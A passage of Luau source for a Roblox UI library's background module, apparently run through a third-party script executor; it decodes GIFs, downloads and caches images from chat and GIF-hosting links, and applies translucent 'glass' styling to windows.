	function BG.lzw(data, dataLen, minCode, out, outLen, prefix, suffix, stack, pause)
		local readu8, writeu8, readu16, writeu16 = buffer.readu8, buffer.writeu8, buffer.readu16, buffer.writeu16
		local band, lshift, rshift = bit32.band, bit32.lshift, bit32.rshift
		local clear = lshift(1, minCode)
		local eoi = clear + 1
		local codeSize = minCode + 1
		local codeMask = lshift(1, codeSize) - 1
		local nextCode = eoi + 1
		local prev, first = -1, 0
		local bits, nbits, dp, op = 0, 0, 0, 0
		local nextPause = 16384
		while op < outLen do
			while nbits < codeSize and dp < dataLen do
				bits += lshift(readu8(data, dp), nbits)
				dp += 1
				nbits += 8
			end
			if nbits < codeSize then
				break
			end
			local code = band(bits, codeMask)
			bits = rshift(bits, codeSize)
			nbits -= codeSize
			if code == clear then
				codeSize = minCode + 1
				codeMask = lshift(1, codeSize) - 1
				nextCode = eoi + 1
				prev = -1
			elseif code == eoi then
				break
			elseif prev == -1 then
				if code >= clear then
					break
				end
				writeu8(out, op, code)
				op += 1
				prev, first = code, code
			else
				local inCode, sp = code, 0
				if code >= nextCode then
					if code > nextCode then
						break
					end
					writeu8(stack, 0, first)
					sp = 1
					code = prev
				end
				while code > eoi and sp < 4096 do
					writeu8(stack, sp, readu8(suffix, code))
					sp += 1
					code = readu16(prefix, code * 2)
				end
				first = band(code, 255)
				writeu8(stack, sp, first)
				sp += 1
				if nextCode < 4096 then
					writeu16(prefix, nextCode * 2, prev)
					writeu8(suffix, nextCode, first)
					nextCode += 1
					if nextCode > codeMask and codeSize < 12 then
						codeSize += 1
						codeMask = lshift(1, codeSize) - 1
					end
				end
				prev = inCode
				while sp > 0 and op < outLen do
					sp -= 1
					writeu8(out, op, readu8(stack, sp))
					op += 1
				end
			end
			if pause and op >= nextPause then
				nextPause = op + 16384
				pause()
			end
		end
		return op
	end

	function BG.scaleInto(dst, dw, dh, src, xmap, ymap)
		local readu32, writeu32 = buffer.readu32, buffer.writeu32
		local o = 0
		for y = 1, dh do
			local row = ymap[y]
			for x = 1, dw do
				writeu32(dst, o, readu32(src, row + xmap[x]))
				o += 4
			end
		end
	end

	function BG.decodeGif(data, opts)
		opts = opts or {}
		local readu8, readu16, writeu32 = buffer.readu8, buffer.readu16, buffer.writeu32
		local band, lshift, rshift = bit32.band, bit32.lshift, bit32.rshift
		local pause = opts.Pause
		local src = buffer.fromstring(data)
		local len = buffer.len(src)
		if len < 13 or buffer.readstring(src, 0, 4) ~= "GIF8" then
			return nil, "that file is not a GIF"
		end
		local W, H = readu16(src, 6), readu16(src, 8)
		if W < 1 or H < 1 then
			return nil, "the GIF has no size"
		end
		local flags = readu8(src, 10)
		local pos = 13
		local gctPos, gctN = nil, 0
		local function readGifColorTable(flags, gctN, gctPos)
			gctN = lshift(1, band(flags, 7) + 1)
			gctPos = pos
			pos += gctN * 3
			return gctN, gctPos
		end
		if band(flags, 0x80) ~= 0 then
			gctN, gctPos = readGifColorTable(flags, gctN, gctPos)
		end
		local total = BG.countGifFrames(src, pos)
		if total < 1 then
			return nil, "the GIF has no frames"
		end
		local step = math.max(1, math.ceil(total / math.max(1, tonumber(opts.MaxFrames) or 120)))

		local outW, outH = W, H
		local tw, th = tonumber(opts.TargetWidth), tonumber(opts.TargetHeight)
		if tw and th and tw > 0 and th > 0 then
			local s = math.max(tw / W, th / H)
			if s < 1 then
				outW, outH = math.max(1, math.floor(W * s + 0.5)), math.max(1, math.floor(H * s + 0.5))
			end
		end
		local cap = tonumber(opts.MaxSide) or 1024
		if outW > cap or outH > cap then
			local s = math.min(cap / outW, cap / outH)
			outW, outH = math.max(1, math.floor(outW * s)), math.max(1, math.floor(outH * s))
		end
		local scaled = outW ~= W or outH ~= H
		local xmap, ymap
		if scaled then
			xmap, ymap = table.create(outW), table.create(outH)
			for x = 1, outW do
				xmap[x] = math.min(W - 1, math.floor((x - 0.5) * W / outW)) * 4
			end
			for y = 1, outH do
				ymap[y] = math.min(H - 1, math.floor((y - 0.5) * H / outH)) * W * 4
			end
		end

		local size = W * H * 4
		local canvas = buffer.create(size)
		local saved = nil
		local out = scaled and buffer.create(outW * outH * 4) or canvas
		local idx = buffer.create(W * H)
		local prefix, suffix, stack = buffer.create(8192), buffer.create(4096), buffer.create(4100)
		local palette = table.create(256, 0)
		local disposal, delay, transparent = 0, 10, -1
		local frameNo, kept, delays = 0, 0, {}

		while pos < len do
			local block = readu8(src, pos)
			pos += 1
			if block == 0x3B then
				break
			end
			if block == 0x21 then
				if pos >= len then
					break
				end
				local label = readu8(src, pos)
				pos += 1
				if label == 0xF9 and pos + 4 < len and readu8(src, pos) >= 4 then
					local pk = readu8(src, pos + 1)
					disposal = band(rshift(pk, 2), 7)
					delay = readu16(src, pos + 2)
					transparent = band(pk, 1) == 1 and readu8(src, pos + 4) or -1
				end
				pos = BG.skipSubBlocks(src, pos, len)
			elseif block == 0x2C then
				if pos + 9 > len then
					break
				end
				local fx, fy = readu16(src, pos), readu16(src, pos + 2)
				local fw, fh = readu16(src, pos + 4), readu16(src, pos + 6)
				local pk = readu8(src, pos + 8)
				pos += 9
				local palPos, palN = gctPos, gctN
				if band(pk, 0x80) ~= 0 then
					palN, palPos = readGifColorTable(pk, palN, palPos)
				end
				if pos >= len then
					break
				end
				local minCode = readu8(src, pos)
				pos += 1
				local runLen, p = 0, pos
				while p < len do
					local n = readu8(src, p)
					p += 1
					if n == 0 then
						break
					end
					runLen += n
					p += n
				end
				local run = buffer.create(math.max(runLen, 1))
				local got = 0
				while pos < len do
					local n = readu8(src, pos)
					pos += 1
					if n == 0 then
						break
					end
					n = math.min(n, len - pos)
					if n <= 0 then
						break
					end
					buffer.copy(run, got, src, pos, n)
					got += n
					pos += n
				end

				if disposal == 3 then
					saved = saved or buffer.create(size)
					buffer.copy(saved, 0, canvas, 0, size)
				end
				local pixels = fw * fh
				if pixels > 0 and minCode >= 1 and minCode <= 8 and palPos then
					if buffer.len(idx) < pixels then
						idx = buffer.create(pixels)
					end
					local count = BG.lzw(run, got, minCode, idx, pixels, prefix, suffix, stack, pause)
					for i = 0, palN - 1 do
						local pp = palPos + i * 3
						if pp + 2 < len then
							palette[i + 1] = readu8(src, pp) + readu8(src, pp + 1) * 256 + readu8(src, pp + 2) * 65536 + 4278190080
						else
							palette[i + 1] = 4278190080
						end
					end
					local rows = band(pk, 0x40) ~= 0 and BG.interlaceRows(fh) or nil
					local visible = math.min(fw, W - fx)
					for r = 0, fh - 1 do
						local rowStart = r * fw
						if rowStart >= count then
							break
						end
						local cy = fy + (rows and rows[r + 1] or r)
						if not (cy < H) then
							continue
						end
						local base = (cy * W + fx) * 4
						for x = 0, math.min(visible, count - rowStart) - 1 do
							local ci = readu8(idx, rowStart + x)
							if ci ~= transparent and ci < palN then
								writeu32(canvas, base + x * 4, palette[ci + 1])
							end
						end
					end
				end

				frameNo += 1
				if (frameNo - 1) % step == 0 then
					kept += 1
					delays[kept] = 0
					if scaled then
						BG.scaleInto(out, outW, outH, canvas, xmap, ymap)
					end
					if opts.OnFrame and opts.OnFrame(kept, outW, outH, out) == false then
						return nil, "a frame could not be saved"
					end
					if pause then
						pause()
					end
				end
				delays[kept] += (delay <= 1 and 10 or delay) * 10

				if disposal == 2 then
					local x0, x1 = math.max(fx, 0), math.min(fx + fw, W)
					if x1 > x0 then
						for y = fy, math.min(fy + fh, H) - 1 do
							buffer.fill(canvas, (y * W + x0) * 4, 0, (x1 - x0) * 4)
						end
					end
				elseif disposal == 3 and saved then
					buffer.copy(canvas, 0, saved, 0, size)
				end
				disposal, delay, transparent = 0, 10, -1
			else
				break
			end
		end
		if kept == 0 then
			return nil, "the GIF has no frames"
		end
		return { width = W, height = H, outWidth = outW, outHeight = outH, delays = delays, sourceFrames = frameNo }
	end

	function BG.pickAccent(px, w, h)
		local readu8 = buffer.readu8
		local n = w * h
		local step = math.max(1, math.floor(n / 8000))
		local weight, sumR, sumG, sumB = table.create(24, 0), table.create(24, 0), table.create(24, 0), table.create(24, 0)
		local samples, colourful = 0, 0
		for i = 0, n - 1, step do
			local o = i * 4
			if not (readu8(px, o + 3) > 127) then
				continue
			end
			samples += 1
			local r, g, b = readu8(px, o), readu8(px, o + 1), readu8(px, o + 2)
			local hue, sat, val = Color3.fromRGB(r, g, b):ToHSV()
			if not (sat > 0.25 and val > 0.2) then
				continue
			end
			local bin = math.floor(hue * 24) % 24 + 1
			local wt = sat * val
			weight[bin] += wt
			sumR[bin] += r * wt
			sumG[bin] += g * wt
			sumB[bin] += b * wt
			colourful += wt
		end
		if samples == 0 or colourful < samples * 0.02 then
			return nil
		end
		local best, bestScore = 1, -1
		for i = 1, 24 do
			local score = weight[i] + 0.5 * (weight[(i - 2) % 24 + 1] + weight[i % 24 + 1])
			if score > bestScore then
				best, bestScore = i, score
			end
		end
		local wt, r, g, b = 0, 0, 0, 0
		for _, pick in ipairs({ { best, 1 }, { (best - 2) % 24 + 1, 0.5 }, { best % 24 + 1, 0.5 } }) do
			local i, k = pick[1], pick[2]
			wt += weight[i] * k
			r += sumR[i] * k
			g += sumG[i] * k
			b += sumB[i] * k
		end
		if wt <= 0 then
			return nil
		end
		local hue, sat, val = Color3.fromRGB(r / wt, g / wt, b / wt):ToHSV()
		local c = Color3.fromHSV(hue, math.clamp(sat, 0.35, 0.85), math.clamp(val, 0.75, 1))
		return { math.floor(c.R * 255 + 0.5), math.floor(c.G * 255 + 0.5), math.floor(c.B * 255 + 0.5) }
	end

	function BG.imageSize(data)
		if type(data) ~= "string" then
			return nil
		end
		local byte = string.byte
		if string.sub(data, 1, 8) == "\137PNG\r\n\26\n" and #data >= 24 then
			local function be32(i)
				local a, b, c, d = byte(data, i, i + 3)
				return ((a * 256 + b) * 256 + c) * 256 + d
			end
			return be32(17), be32(21)
		end
		if string.sub(data, 1, 2) == "\255\216" then
			local p, n = 3, #data
			while p + 8 <= n do
				local m = byte(data, p + 1)
				if byte(data, p) ~= 255 or m == 255 then
					p += 1
				elseif m == 0xD8 or m == 0x01 or (m >= 0xD0 and m <= 0xD7) then
					p += 2
				elseif m == 0xD9 or m == 0xDA then
					return nil
				elseif m >= 0xC0 and m <= 0xCF and m ~= 0xC4 and m ~= 0xC8 and m ~= 0xCC then
					return byte(data, p + 7) * 256 + byte(data, p + 8), byte(data, p + 5) * 256 + byte(data, p + 6)
				else
					p += 2 + byte(data, p + 2) * 256 + byte(data, p + 3)
				end
			end
		end
		return nil
	end

	function BG.fileExists(path)
		if type(isfile) ~= "function" then
			return false
		end
		local ok, yes = pcall(isfile, path)
		return ok and yes == true
	end
	function BG.folderExists(path)
		if type(isfolder) ~= "function" then
			return false
		end
		local ok, yes = pcall(isfolder, path)
		return ok and yes == true
	end
	function BG.makeFolders(path)
		if type(makefolder) ~= "function" then
			return
		end
		local built = ""
		for _, part in ipairs(string.split(path, "/")) do
			if part == "" then
				continue
			end
			built = (built == "") and part or (built .. "/" .. part)
			if not BG.folderExists(built) then
				pcall(makefolder, built)
			end
		end
	end
	function BG.customAsset(path)
		local load = getcustomasset or getsynasset
		if type(load) ~= "function" then
			return nil, "your executor has no getcustomasset, so only rbxassetid works"
		end
		local stop = os.clock() + 5
		while true do
			local ok, id = pcall(load, path)
			if ok and type(id) == "string" and id ~= "" then
				return id
			end
			if os.clock() > stop then
				return nil, "could not load " .. tostring(path)
			end
			task.wait(0.2)
		end
	end

	function BG.hash(data)
		local h, n = 2166136261, #data
		local stride = math.max(1, math.floor(n / 262144))
		local byte, bxor, lshift = string.byte, bit32.bxor, bit32.lshift
		for i = 1, n, stride do
			h = bxor(h, byte(data, i))
			h = (lshift(h, 24) + h * 403) % 4294967296
		end
		return string.format("%08x%x", h, n)
	end

	function BG.sniff(data)
		if string.sub(data, 1, 4) == "GIF8" then
			return "gif"
		end
		if string.sub(data, 1, 8) == "\137PNG\r\n\26\n" then
			return "png"
		end
		if string.sub(data, 1, 3) == "\255\216\255" then
			return "jpg"
		end
		return nil
	end

	function BG.evenDelays(n, settings)
		local ms = 1000 / math.clamp(tonumber(settings.FPS) or 15, 1, 60)
		local out = table.create(n)
		for i = 1, n do
			out[i] = ms
		end
		return out
	end

	function BG.still(value, folder)
		if type(value) == "number" then
			return "rbxassetid://" .. math.floor(value)
		end
		local text = tostring(value)
		if string.match(text, "^rbxasset") or string.match(text, "^rbxthumb://") then
			return text
		end
		if string.match(text, "^%d+$") then
			return "rbxassetid://" .. text
		end
		local path = string.gsub(text, "\\", "/")
		if not BG.fileExists(path) and BG.fileExists(folder .. "/" .. path) then
			path = folder .. "/" .. path
		end
		return BG.customAsset(path)
	end

	function BG.folderFrames(path, settings)
		if type(listfiles) ~= "function" then
			return nil, "your executor has no listfiles"
		end
		local ok, files = pcall(listfiles, path)
		if not ok or type(files) ~= "table" then
			return nil, "could not read the folder " .. path
		end
		local list = {}
		for _, file in ipairs(files) do
			file = string.gsub(tostring(file), "\\", "/")
			local lower = string.lower(file)
			if string.match(lower, "%.png$") or string.match(lower, "%.jpe?g$") then
				local name = string.match(file, "([^/]+)$") or file
				table.insert(list, { path = file, name = name, n = tonumber(string.match(name, "(%d+)")) or math.huge })
			end
		end
		if #list == 0 then
			return nil, "no .png or .jpg frames in " .. path
		end
		table.sort(list, function(a, b)
			if a.n ~= b.n then
				return a.n < b.n
			end
			return a.name < b.name
		end)
		local ids = {}
		for i, entry in ipairs(list) do
			local id, err = BG.customAsset(entry.path)
			if not id then
				return nil, err
			end
			ids[i] = id
		end
		return { kind = #ids > 1 and "frames" or "image", ids = ids, delays = BG.evenDelays(#ids, settings) }
	end

	function BG.gifFrames(data, folder, settings, target, status, alive)
		if type(buffer) ~= "table" then
			return nil, "your executor is too old to read GIFs"
		end
		if type(writefile) ~= "function" or type(readfile) ~= "function" then
			return nil, "your executor can't save files, so GIFs won't work"
		end
		local maxFrames = math.clamp(math.floor(tonumber(settings.MaxFrames) or 120), 1, 400)
		local key = string.format("%s_%dx%d_%d_v%d", BG.hash(data), target.X, target.Y, maxFrames, BG.CACHE_VERSION)
		local dir = folder .. "/cache/" .. key
		local metaPath = dir .. "/frames.json"
		local function frameFile(i)
			return dir .. "/" .. key .. "_" .. i .. ".png"
		end
		local function oldFrameFile(i)
			return dir .. "/" .. i .. ".png"
		end
		local meta
		if BG.fileExists(metaPath) then
			local ok, decoded = pcall(function()
				return HttpService:JSONDecode(readfile(metaPath))
			end)
			if ok and type(decoded) == "table" and type(decoded.delays) == "table" and #decoded.delays > 0 then
				local n = #decoded.delays
				if BG.fileExists(frameFile(n)) then
					meta = decoded
				elseif BG.fileExists(oldFrameFile(n)) then
					meta = decoded
					for i = 1, n do
						if not BG.fileExists(frameFile(i)) then
							local okRead, body = pcall(readfile, oldFrameFile(i))
							if not (okRead and type(body) == "string" and pcall(writeLarge, frameFile(i), body)) then
								meta = nil
								break
							end
						end
						if type(delfile) == "function" then
							pcall(delfile, oldFrameFile(i))
						end
						if i % 8 == 0 then
							task.wait()
						end
					end
				end
			end
		end
		if not meta then
			if settings.CacheOnly then
				return nil, "not converted yet"
			end
			status("converting")
			BG.makeFolders(dir)
			local last = os.clock()
			local function pause()
				if not (os.clock() - last > 0.012) then
					return
				end
				task.wait()
				last = os.clock()
				if alive and not alive() then
					error("replaced", 0)
				end
			end
			local accent
			local info, err = BG.decodeGif(data, {
				TargetWidth = target.X,
				TargetHeight = target.Y,
				MaxFrames = maxFrames,
				Pause = pause,
				OnFrame = function(i, w, h, px)
					if i == 1 then
						local ok, got = pcall(BG.pickAccent, px, w, h)
						accent = ok and got or nil
					end
					return (pcall(writeLarge, frameFile(i), BG.encodePng(w, h, px, pause)))
				end,
			})
			if not info then
				return nil, err
			end
			meta = {
				delays = info.delays,
				width = info.outWidth,
				height = info.outHeight,
				sourceWidth = info.width,
				sourceHeight = info.height,
				sourceFrames = info.sourceFrames,
				accent = accent or false,
			}
			pcall(writeLarge, metaPath, HttpService:JSONEncode(meta))
		end
		if meta.accent == nil and not settings.CacheOnly then
			local got
			local last = os.clock()
			pcall(BG.decodeGif, data, {
				TargetWidth = 128,
				TargetHeight = 128,
				MaxFrames = 1,
				Pause = function()
					if os.clock() - last > 0.012 then
						task.wait()
						last = os.clock()
					end
				end,
				OnFrame = function(_, w, h, px)
					local ok, c = pcall(BG.pickAccent, px, w, h)
					got = ok and c or nil
					return false
				end,
			})
			meta.accent = got or false
			pcall(writeLarge, metaPath, HttpService:JSONEncode(meta))
		end
		local ids = {}
		for i = 1, #meta.delays do
			local id, err = BG.customAsset(frameFile(i))
			if not id then
				return nil, err
			end
			ids[i] = id
		end
		return {
			kind = #ids > 1 and "gif" or "image",
			ids = ids,
			delays = meta.delays,
			width = meta.width,
			height = meta.height,
			sourceWidth = meta.sourceWidth,
			sourceHeight = meta.sourceHeight,
			accent = meta.accent or nil,
		}
	end

	function BG.unwrapDiscordProxy(host, path)
		if not string.match(host, "^images%-ext%-%d+%.discordapp%.net$") then
			return nil
		end
		local rest = string.match(path, "^/external/[^/]+/(.+)$")
		if not rest then
			return nil
		end
		local query = ""
		local q, after = string.match(rest, "^(%%3[Ff][^/]*)/(.+)$")
		if q then
			query = string.gsub(q, "%%(%x%x)", function(h)
				return string.char(tonumber(h, 16))
			end)
			rest = after
		end
		local scheme, tail = string.match(rest, "^(https?)/(.+)$")
		if not scheme then
			return nil
		end
		return scheme .. "://" .. tail .. query
	end

	function BG.gifSibling(host, path)
		local stem, ext = string.match(path, "^(.+)%.(%w+)$")
		if not stem then
			return nil
		end
		ext = string.lower(ext)
		if ext ~= "mp4" and ext ~= "webm" and ext ~= "webp" and ext ~= "gifv" then
			return nil
		end
		if host == "static.klipy.com" or host == "i.imgur.com" or host == "i.giphy.com" or string.match(host, "^media%d*%.giphy%.com$") then
			return "https://" .. host .. stem .. ".gif"
		end
		if string.match(host, "^media%d*%.tenor%.com$") or host == "c.tenor.com" then
			local id, name = string.match(stem, "^/([%w_%-]+)/([^/]+)$")
			if id and #id > 5 then
				return "https://" .. host .. "/" .. string.sub(id, 1, -6) .. "AAAAC/" .. name .. ".gif"
			end
		end
		return nil
	end

	function BG.linkInfo(url)
		local host, path, query = string.match(url, "^https?://([^/%?#]+)([^%?#]*)%??([^#]*)")
		if not host then
			return url, url, false
		end
		host = string.lower(host)
		local inner = BG.unwrapDiscordProxy(host, path)
		if inner then
			return BG.linkInfo(inner)
		end
		local gif = BG.gifSibling(host, path)
		if gif then
			return gif, gif, false
		end
		if (host == "media.discordapp.net" or host == "cdn.discordapp.com") and string.match(path, "^/attachments/") then
			local keep = {}
			for pair in string.gmatch(query, "[^&]+") do
				local name = string.match(pair, "^([^=]*)")
				if name == "ex" or name == "is" or name == "hm" then
					table.insert(keep, pair)
				end
			end
			return "https://cdn.discordapp.com" .. path .. (#keep > 0 and ("?" .. table.concat(keep, "&")) or ""), "discord:" .. path, true
		end
		return url, url, false
	end

	function BG.download(url, discord, folder)
		local replies = {}
		local function usable(body)
			if type(body) ~= "string" or not BG.sniff(body) then
				return false
			end
			local _, mangled = string.gsub(string.sub(body, 1, 65536), "\239\191\189", "")
			return mangled < 8
		end
		local req = (syn and syn.request) or http_request or request or (http and http.request)
		if type(req) == "function" then
			local ok, res = pcall(req, { Url = url, Method = "GET" })
			if ok and type(res) == "table" then
				local body = res.Body or res.body
				if usable(body) then
					return body
				end
				table.insert(replies, { code = tonumber(res.StatusCode or res.Status or res.status_code), body = body })
			end
		end
		local ok, body = pcall(function()
			return game:HttpGet(url)
		end)
		if ok and usable(body) then
			return body
		end
		table.insert(replies, { body = ok and body or nil, err = not ok and tostring(body) or nil })

		local code, sample, damaged, err = nil, "", false, nil
		for _, reply in ipairs(replies) do
			code = code or reply.code
			err = err or reply.err
			if not (type(reply.body) == "string" and reply.body ~= "") then
				continue
			end
			if BG.sniff(reply.body) then
				damaged = true
			end
			if sample == "" then
				sample = string.sub(reply.body, 1, 512)
			end
		end
		local expired = string.find(sample, "no longer available", 1, true) or code == 403 or code == 404
		if discord and (expired or string.find(tostring(err), "40[34]")) then
			return nil, "the Discord link expired - copy it from Discord again"
		end
		if damaged then
			return nil, "your executor broke the download - save the GIF in " .. folder .. " and type its name"
		end
		if expired then
			return nil, "the link is dead (" .. (code or 404) .. ")"
		end
		if string.sub(sample, 5, 8) == "ftyp" then
			return nil, "that link is a video (MP4) - copy a GIF link instead"
		end
		if string.sub(sample, 1, 4) == "\26\69\223\163" then
			return nil, "that link is a video (WEBM) - copy a GIF link instead"
		end
		if string.sub(sample, 1, 4) == "RIFF" and string.sub(sample, 9, 12) == "WEBP" then
			if string.match(string.lower(string.match(url, "^[^%?#]*")), "%.gif$") then
				return nil, "that file is a WEBP named .gif - turn it into a real GIF (ezgif.com/webp-to-gif)"
			end
			return nil, "that link is a WEBP - turn it into a GIF first (ezgif.com/webp-to-gif)"
		end
		if string.match(sample, "^%s*<") then
			return nil, "that link is a web page - copy the link of the GIF itself"
		end
		if code then
			return nil, "the link gave error " .. code
		end
		return nil, "download failed" .. (err and (": " .. err) or "")
	end

	function BG.resolve(source, settings, target, status, alive)
		local folder = string.gsub(tostring(Library.BackgroundFolder or "Oxidelib/backgrounds"), "/+$", "")
		if type(source) == "number" then
			return { kind = "image", ids = { "rbxassetid://" .. math.floor(source) } }
		end
		if type(source) == "table" then
			local ids = {}
			for _, value in ipairs(source) do
				local id, err = BG.still(value, folder)
				if not id then
					return nil, err
				end
				table.insert(ids, id)
			end
			if #ids == 0 then
				return nil, "the frame list is empty"
			end
			return { kind = #ids > 1 and "frames" or "image", ids = ids, delays = BG.evenDelays(#ids, settings) }
		end

		local text = string.match(tostring(source), "^%s*(.-)%s*$")
		if string.match(text, "^rbxasset") or string.match(text, "^rbxthumb://") then
			return { kind = "image", ids = { text } }
		end
		if string.match(text, "^%d+$") then
			return { kind = "image", ids = { "rbxassetid://" .. text } }
		end

		local data, savedPath
		if string.match(text, "^https?://") then
			local fetchUrl, key, discord = BG.linkInfo(text)
			local stem = folder .. "/cache/url_" .. BG.hash(key)
			local function readSaved()
				for _, ext in ipairs({ "gif", "png", "jpg" }) do
					local path = stem .. "." .. ext
					if not BG.fileExists(path) then
						continue
					end
					local ok, body = pcall(readfile, path)
					if ok and type(body) == "string" and BG.sniff(body) == ext then
						return body, path
					end
				end
				return nil
			end
			if not settings.Refresh then
				data, savedPath = readSaved()
			end
			if not data then
				if settings.CacheOnly then
					return nil, "not saved yet"
				end
				status("downloading")
				local body, err = BG.download(fetchUrl, discord, folder)
				if body then
					data = body
					if type(writefile) == "function" then
						BG.makeFolders(folder .. "/cache")
						local kind = BG.sniff(body)
						for _, ext in ipairs({ "gif", "png", "jpg" }) do
							if ext ~= kind and BG.fileExists(stem .. "." .. ext) and type(delfile) == "function" then
								pcall(delfile, stem .. "." .. ext)
							end
						end
						if pcall(writeLarge, stem .. "." .. kind, body) then
							savedPath = stem .. "." .. kind
						end
					end
				else
					data, savedPath = readSaved()
					if not data then
						return nil, err
					end
				end
			end
		else
			local path = string.gsub(text, "\\", "/")
			if not BG.fileExists(path) and not BG.folderExists(path) then
				local inFolder = folder .. "/" .. path
				if BG.fileExists(inFolder) or BG.folderExists(inFolder) then
					path = inFolder
				end
			end
			if BG.folderExists(path) then
				return BG.folderFrames(path, settings)
			end
			if not BG.fileExists(path) then
				return nil, "can't find " .. text .. " in your workspace or in " .. folder
			end
			local ext = string.lower(string.match(path, "%.(%w+)$") or "")
			if ext == "png" or ext == "jpg" or ext == "jpeg" then
				local id, err = BG.customAsset(path)
				if not id then
					return nil, err
				end
				local okRead, body = pcall(readfile, path)
				local w, h = BG.imageSize(okRead and body or nil)
				return { kind = "image", ids = { id }, width = w, height = h }
			end
			local ok, body = pcall(readfile, path)
			if not ok or type(body) ~= "string" or body == "" then
				return nil, "could not read " .. path
			end
			data = body
		end

		local kind = BG.sniff(data)
		if kind == "gif" then
			return BG.gifFrames(data, folder, settings, target, status, alive)
		end
		if kind == "png" or kind == "jpg" then
			local path = savedPath
			if not path then
				if type(writefile) ~= "function" then
					return nil, "your executor can't save files"
				end
				BG.makeFolders(folder .. "/cache")
				path = folder .. "/cache/" .. BG.hash(data) .. "." .. kind
				if not BG.fileExists(path) and not pcall(writeLarge, path, data) then
					return nil, "couldn't save the picture"
				end
			end
			local id, err = BG.customAsset(path)
			if not id then
				return nil, err
			end
			local w, h = BG.imageSize(data)
			return { kind = "image", ids = { id }, width = w, height = h }
		end
		if string.sub(data, 1, 4) == "RIFF" and string.sub(data, 9, 12) == "WEBP" then
			return nil, "that is a WEBP - turn it into a GIF first (ezgif.com/webp-to-gif)"
		end
		if string.match(data, "^%s*<") then
			return nil, "that link is a web page - copy the link of the GIF itself"
		end
		return nil, "only GIF, PNG and JPG work"
	end

	function BG.state(win)
		local bg = win._bg
		if not bg then
			bg = {
				token = 0,
				dim = 0.45,
				cards = 0.25,
				speed = 1,
				scale = "Crop",
				status = "off",
				orig = setmetatable({}, { __mode = "k" }),
				hosts = {},
			}
			win._bg = bg
		end
		return bg
	end

	function BG.untrack(win, conn)
		local list = win._connections
		local i = list and table.find(list, conn)
		if i then
			table.remove(list, i)
		end
	end

	function BG.setProp(win, inst, prop, value)
		local rec = win._fadeOrig and win._fadeOrig[inst]
		if rec and rec[prop] ~= nil then
			rec[prop] = value
			if win._isInnerHidden and win._isInnerHidden() then
				return
			end
		end
		inst[prop] = value
	end

	function BG.designValue(win, inst, prop)
		if win._isInnerHidden and win._isInnerHidden() then
			local rec = win._fadeOrig and win._fadeOrig[inst]
			if rec and rec[prop] ~= nil then
				return rec[prop]
			end
		end
		return inst[prop]
	end

	function BG.glassWant(win, inst)
		local bg = win._bg
		if inst == win._brand then
			return bg.cards
		end
		local key = inst:GetAttribute("Theme_BackgroundColor3")
		if key == "CardBg" or key == "HotbarBg" then
			return bg.cards
		end
		if key == "WindowBg" then
			return 1
		end
		return nil
	end

	function BG.glassOne(win, inst)
		local bg = win._bg
		if not (bg and bg.glass) or not inst:IsA("GuiObject") then
			return
		end
		if bg.layer and (inst == bg.layer or inst:IsDescendantOf(bg.layer)) then
			return
		end
		if inst:GetAttribute("OxidelibPlate") then
			inst.Visible = true
		end
		local want = BG.glassWant(win, inst)
		local base = bg.orig[inst]
		if want == nil then
			if base ~= nil then
				bg.orig[inst] = nil
				BG.setProp(win, inst, "BackgroundTransparency", base)
			end
			return
		end
		if base == nil then
			base = BG.designValue(win, inst, "BackgroundTransparency")
			if base >= 1 then
				return
			end
			bg.orig[inst] = base
		end
		BG.setProp(win, inst, "BackgroundTransparency", math.max(base, want))
	end

	function BG.glassMask(win)
		local bg = win._bg
		local mask = win._sidebar and win._sidebar:FindFirstChild("WatermarkMask", true)
		if mask then
			BG.setProp(win, mask, "ImageTransparency", (bg and bg.glass) and (1 - bg.dim) or 0)
		end
	end

	function BG.setGlass(win, on)
		local bg = BG.state(win)
		if on then
			bg.glass = true
			for _, d in ipairs(win.Main:GetDescendants()) do
				BG.glassOne(win, d)
			end
			if not bg.addConn then
				bg.addConn = win.Main.DescendantAdded:Connect(function(d)
					task.defer(function()
						if d.Parent then
							BG.glassOne(win, d)
						end
					end)
				end)
				trackConn(win, bg.addConn)
			end
		else
			bg.glass = false
			if bg.addConn then
				bg.addConn:Disconnect()
				BG.untrack(win, bg.addConn)
				bg.addConn = nil
			end
			for inst, base in pairs(bg.orig) do
				if inst.Parent then
					BG.setProp(win, inst, "BackgroundTransparency", base)
				end
			end
			table.clear(bg.orig)
			for _, d in ipairs(win.Main:GetDescendants()) do
				if d:GetAttribute("OxidelibPlate") then
					d.Visible = false
				end
			end
		end
		BG.glassMask(win)
	end

	function BG.onPaint(inst)
		for _, win in ipairs(Library._windowObjects) do
			local bg = win._bg
			if bg and bg.glass and win.Main and inst:IsDescendantOf(win.Main) then
				BG.glassOne(win, inst)
				return
			end
		end
	end

	function BG.clear(win)
		local bg = win._bg
		if not bg then
			return
		end
		if bg.animConn then
			bg.animConn:Disconnect()
			BG.untrack(win, bg.animConn)
			bg.animConn = nil
		end
		if bg.layer then
			bg.layer:Destroy()
		end
		bg.layer, bg.tint, bg.labels, bg.delays, bg.ready = nil, nil, nil, nil, false
		BG.mirrorsOff(win)
		bg.ids, bg.shown, bg.accent = nil, nil, nil
		BG.paintHotbar(win)
	end

	function BG.step(win, dt)
		local bg = win._bg
		local labels = bg and bg.labels
		if not (labels and bg.ready) or #labels < 2 then
			return
		end
		if not (win.Main.Visible and win.ScreenGui.Enabled and win._uiVisible ~= false) and not BG.outsideMirrorShown(bg) then
			return
		end
		local delays, n = bg.delays, #labels
		bg.clock += dt * 1000 * bg.speed
		local cur, guard = bg.index, 0
		while bg.clock >= (delays[cur] or 100) and guard < n do
			bg.clock -= (delays[cur] or 100)
			cur = cur % n + 1
			guard += 1
		end
		if guard >= n then
			bg.clock = 0
		end
		if cur == bg.index then
			return
		end
		labels[bg.index].Visible = false
		labels[cur].Visible = true
		bg.index = cur
		local id = bg.ids and bg.ids[cur]
		for _, entry in ipairs(bg.hosts) do
			for _, img in ipairs(entry.imgs or {}) do
				img.Image = id
			end
		end
	end

	BG.SCALES = { Crop = Enum.ScaleType.Crop, Stretch = Enum.ScaleType.Stretch, Fit = Enum.ScaleType.Fit }

	function BG.scaleMode(v)
		if type(v) == "table" then
			v = v[1]
		end
		v = string.lower(tostring(v or ""))
		if v == "fill" then
			return "Crop"
		end
		for name in pairs(BG.SCALES) do
			if string.lower(name) == v then
				return name
			end
		end
		return nil
	end

	function BG.preload(list, seconds, wanted)
		local done = false
		task.spawn(function()
			pcall(function()
				game:GetService("ContentProvider"):PreloadAsync(list)
			end)
			done = true
		end)
		local stop = os.clock() + seconds
		while not done and os.clock() < stop and wanted() do
			task.wait()
		end
	end

	function BG.show(win, result)
		local bg = BG.state(win)
